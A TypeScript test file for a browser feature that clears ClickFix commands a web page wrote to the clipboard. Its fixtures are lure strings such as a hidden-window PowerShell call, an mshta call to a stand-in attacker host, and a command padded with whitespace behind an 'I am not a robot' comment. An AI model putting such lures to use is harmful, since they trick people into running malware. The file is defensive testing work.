// What the UI page compares the clipboard with before it removes a command a page
// copied (src/app/clipboard.ts, `holdsWritten`; the browser's side is
// crates/app/src/security/clickfix/removal.rs). Run by `npm test` with Node's test
// runner.

import assert from "node:assert/strict";
import { test } from "node:test";
import { holdsWritten } from "../src/app/clipboard.ts";

const whole = (text: string) => ({ text, cut: false });

test("only a clipboard holding what the page wrote is emptied", () => {
  const written = [whole("powershell -w hidden"), whole("mshta https://evil.invalid")];
  assert.ok(holdsWritten("powershell -w hidden", written));
  assert.ok(holdsWritten("mshta https://evil.invalid", written));
  // What the user copied, nothing, or a longer or shorter text stays.
  assert.ok(!holdsWritten("my own notes", written));
  assert.ok(!holdsWritten("", written));
  assert.ok(!holdsWritten("powershell -w hidden && more", written));
  assert.ok(!holdsWritten("powershell -w", written));
  assert.ok(!holdsWritten("powershell -w hidden", []));
});

test("line endings do not tell the page's text apart from the clipboard's", () => {
  const written = [whole("cmd /c start x\n:: I am not a robot\r\n")];
  assert.ok(holdsWritten("cmd /c start x\r\n:: I am not a robot\r\n", written));
  assert.ok(holdsWritten("cmd /c start x\n:: I am not a robot\n", written));
  assert.ok(!holdsWritten("cmd /c start x :: I am not a robot ", written));
});

test("a text cut on its way to the browser matches the clipboard's start", () => {
  const cut = [{ text: "powershell -c x" + " ".repeat(20), cut: true }];
  assert.ok(holdsWritten("powershell -c x" + " ".repeat(5000) + "# robot", cut));
  assert.ok(!holdsWritten("my powershell -c x" + " ".repeat(20), cut));
  // An empty report never matches, cut or not.
  assert.ok(!holdsWritten("anything", [{ text: "", cut: true }]));
});
